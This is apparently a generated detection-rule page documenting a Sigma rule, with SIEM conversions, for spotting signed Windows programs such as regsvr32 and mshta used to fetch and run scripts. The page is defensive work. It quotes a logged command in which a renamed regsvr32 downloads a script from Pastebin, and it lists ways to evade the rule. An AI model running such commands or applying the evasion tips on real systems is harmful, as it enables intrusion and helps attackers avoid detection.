<!-- Made by `ruleproof convert` from rules/, cases/, queries/ and results/. Do not edit by hand. -->
[RuleProof](../../README.md) / [All 16 rules](README.md)

# Trusted program runs a script

Some companies only allow programs signed by Microsoft. Attackers get around that by asking a signed program, such as regsvr32 or mshta, to download and run their script.

| ATT&CK | Severity | First lab | Second lab | Alerts on normal machines |
|---|---|---|---|---|
| [T1218.005](https://attack.mitre.org/techniques/T1218/005/) Mshta<br>[T1218.010](https://attack.mitre.org/techniques/T1218/010/) Regsvr32<br>[T1218.011](https://attack.mitre.org/techniques/T1218/011/) Rundll32<br>[T1220](https://attack.mitre.org/techniques/T1220/) XSL Script Processing | High | 17 recordings | 4 of 6 | 0 on seven machines |

## The alert

<picture>
  <source media="(prefers-color-scheme: dark)" srcset="../images/rules/script-proxy-execution-dark.png">
  <img width="600" src="../images/rules/script-proxy-execution-light.png" alt="Windows event 1 from IEWIN7, with the parts that give the attack away marked in yellow. The same record is below as text.">
</picture>

Sysmon event 1 command lines. A web address, inline JavaScript or an unusual DLL function passed to one of these programs gives it away.

jabber.exe is a renamed copy of regsvr32. It downloads a script from Pastebin and runs it. A rule that looks for the name regsvr32.exe sees nothing.

<details>
<summary>The same record as text</summary>

```
Channel      Microsoft-Windows-Sysmon/Operational
EventID      1
Computer     IEWIN7
RecordID     16839
Time         2019-05-12T18:48:52.2197548Z
Image        C:\ProgramData\jabber.exe
CommandLine  jabber.exe  /u /s /i:http://pastebin.com/raw/H4A4iDTA .\jabber.dll
ParentImage  C:\Windows\System32\cmd.exe
```

From `exec_sysmon_1_lolbin_renamed_regsvr32_scrobj.evtx`.

</details>

## What to do first

1. Open the web address only in a sandbox, or look it up in a threat intelligence service.
2. List what the program started next. A shell is a strong sign.
3. Find how the user got here: email, browser or another program.
4. Block the address and search for it across all hosts.

## How an attacker avoids it

- Use a local .hta or .cpl file in a folder the rule does not list.
- Use cmstp, msxsl, hh or another program that is not covered.
- Break up the command line with quotes or carets.

## The rule

```yaml
logsource:
  product: windows
  category: process_creation
detection:
  # No image name here, so a renamed copy of regsvr32 is still caught.
  selection_scriptlet:
    CommandLine|contains:
      - '/i:http'
      - 'scrobj.dll'
  selection_mshta:
    Image|endswith: '\mshta.exe'
    CommandLine|contains:
      - 'http'
      - 'javascript:'
      - 'vbscript:'
      - '\Temporary Internet Files\'
      - '\Users\Public\'
  selection_rundll32:
    Image|endswith: '\rundll32.exe'
    CommandLine|contains:
      - 'javascript:'
      - 'url.dll,OpenURL'
      - 'url.dll,FileProtocolHandler'
      - 'ieframe.dll,OpenURL'
      - 'shdocvw.dll,OpenURL'
      - 'zipfldr.dll,RouteTheCall'
      - 'advpack.dll,RegisterOCX'
      - 'pcwutl.dll,LaunchApplication'
  selection_wmic:
    Image|endswith: '\wmic.exe'
    CommandLine|contains|all:
      - '/format:'
      - 'http'
  condition: 1 of selection_*
```

[Open the full rule](../../rules/script-proxy-execution.yml)

The first draft alerted on every use of regsvr32, mshta and rundll32, and raised 67 false alerts from software installers. The final rule looks at how they are used. It also dropped the program name for regsvr32, which is how it catches the renamed copy.

Behaviour beats names. The final rule is far quieter and still catches an attack that the noisy version missed.

<details>
<summary>The first draft</summary>

```yaml
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith:
      - '\regsvr32.exe'
      - '\mshta.exe'
      - '\rundll32.exe'
  condition: selection
```

</details>

## Results

| Normal machine | Used for | Events checked | Alerts |
|---|---|---:|---:|
| Windows 10 | tuning | 2,215 | 0 |
| Server 2022, domain controller | tuning | 3,759 | 0 |
| Server 2022 | tuning | 1,274 | 0 |
| Windows 7 | the locked test | 659 | 0 |
| Windows 11 | the locked test | 2,246 | 0 |
| Windows 11, from 2023 | the locked test | 2,323 | 0 |
| Server 2022 on Azure | the locked test | 2,617 | 0 |

**Found in the first lab**

- `PanacheSysmon_vs_AtomicRedTeam01.evtx`, records 3766, 4032, 4033, 4037, 4038
- `panache_sysmon_vs_EDRTestingScript.evtx`, records 4904, 4929, 4931, 4941, 4971, 4977
- `exec_persist_rundll32_mshta_scheduledtask_sysmon_1_3_11.evtx`, records 4126, 4127
- `exec_sysmon_1_11_lolbin_rundll32_openurl_FileProtocolHandler.evtx`, records 16388, 16390, 16391, 16392, 16395
- `exec_sysmon_1_11_lolbin_rundll32_shdocvw_openurl.evtx`, record 16438
- `exec_sysmon_1_11_lolbin_rundll32_zipfldr_RouteTheCall.evtx`, record 16443
- `exec_sysmon_1_7_jscript9_defense_evasion.evtx`, record 18851
- `exec_sysmon_1_lolbin_renamed_regsvr32_scrobj.evtx`, record 16839. Renamed regsvr32, missed by the first draft.
- `exec_sysmon_1_lolbin_rundll32_advpack_RegisterOCX.evtx`, record 16452
- `exec_sysmon_1_rundll32_pcwutl_LaunchApplication.evtx`, record 16507
- `exec_sysmon_lobin_regsvr32_sct.evtx`, record 16792
- `exec_wmic_xsl_internet_sysmon_3_1_11.evtx`, record 892
- `sysmon_lolbas_rundll32_zipfldr_routethecall_shell.evtx`, record 10674
- `sysmon_mshta_sharpshooter_stageless_meterpreter.evtx`, record 7648
- `LM_wmi_PoisonHandler_Mr-Un1k0d3r_sysmon_1_13.evtx`, records 336, 340
- `maldoc_mshta_via_shellbrowserwind_rundll32.evtx`, record 556720
- `sysmon_1_persist_bitsjob_SetNotifyCmdLine.evtx`, record 17287

**Found in the second lab**

- Mshta Javascript GetObject Sct
- Mshta VBScript Execute PowerShell
- Empire Regsvr32 Execution
- WMIC Remote XSL Jscript Execution

**Not found, and why**

- Mshta HTML Application (HTA) Execution: A local .hta file in the Startup folder. The rule only lists two suspicious folders.
- Control Panel Execution: rundll32 opening a malicious .cpl file with a normal-looking command.
- `LM_DCOM_MSHTA_LethalHTA_Sysmon_3_1.evtx`: mshta was started remotely with only "-Embedding", so the command line shows nothing.
- `exec_msxsl_xsl_sysmon_1_7.evtx`: msxsl.exe is not covered.
- `sysmon_1_11_rundll32_cpl_ostap.evtx`: A malicious Control Panel file.
- `Sysmon 7  Update Session Orchestrator Dll Hijack.evtx`: rundll32 running a planted DLL with a made-up function name.

## In your SIEM

<details>
<summary>Elasticsearch, tested on 339,711 events</summary>

```lucene
winlog.channel:Microsoft\-Windows\-Sysmon\/Operational AND (event.code:1 AND ((process.command_line:(*\/i\:http* OR *scrobj.dll*)) OR (process.executable:*\\mshta.exe AND (process.command_line:(*http* OR *javascript\:* OR *vbscript\:* OR *\\Temporary\ Internet\ Files\\* OR *\\Users\\Public\\*))) OR (process.executable:*\\rundll32.exe AND (process.command_line:(*javascript\:* OR *url.dll,OpenURL* OR *url.dll,FileProtocolHandler* OR *ieframe.dll,OpenURL* OR *shdocvw.dll,OpenURL* OR *zipfldr.dll,RouteTheCall* OR *advpack.dll,RegisterOCX* OR *pcwutl.dll,LaunchApplication*))) OR (process.executable:*\\wmic.exe AND (process.command_line:*\/format\:* AND process.command_line:*http*))))
```

</details>

<details>
<summary>Splunk, converted but not run</summary>

```spl
source="WinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=1 (CommandLine IN ("*/i:http*", "*scrobj.dll*") OR (Image="*\\mshta.exe" (CommandLine IN ("*http*", "*javascript:*", "*vbscript:*", "*\\Temporary Internet Files\\*", "*\\Users\\Public\\*"))) OR (Image="*\\rundll32.exe" (CommandLine IN ("*javascript:*", "*url.dll,OpenURL*", "*url.dll,FileProtocolHandler*", "*ieframe.dll,OpenURL*", "*shdocvw.dll,OpenURL*", "*zipfldr.dll,RouteTheCall*", "*advpack.dll,RegisterOCX*", "*pcwutl.dll,LaunchApplication*"))) OR (Image="*\\wmic.exe" CommandLine="*/format:*" CommandLine="*http*"))
```

</details>

<details>
<summary>Microsoft Defender XDR, converted but not run</summary>

```kusto
DeviceProcessEvents
| where (ProcessCommandLine contains "/i:http" or ProcessCommandLine contains "scrobj.dll") or (FolderPath endswith "\\mshta.exe" and (ProcessCommandLine contains "http" or ProcessCommandLine contains "javascript:" or ProcessCommandLine contains "vbscript:" or ProcessCommandLine contains "\\Temporary Internet Files\\" or ProcessCommandLine contains "\\Users\\Public\\")) or (FolderPath endswith "\\rundll32.exe" and (ProcessCommandLine contains "javascript:" or ProcessCommandLine contains "url.dll,OpenURL" or ProcessCommandLine contains "url.dll,FileProtocolHandler" or ProcessCommandLine contains "ieframe.dll,OpenURL" or ProcessCommandLine contains "shdocvw.dll,OpenURL" or ProcessCommandLine contains "zipfldr.dll,RouteTheCall" or ProcessCommandLine contains "advpack.dll,RegisterOCX" or ProcessCommandLine contains "pcwutl.dll,LaunchApplication")) or (FolderPath endswith "\\wmic.exe" and (ProcessCommandLine contains "/format:" and ProcessCommandLine contains "http"))
```

</details>

---

Previous: [Event log cleared](event-log-cleared.md). Next: [UAC bypass via registry](uac-bypass-registry-hijack.md).
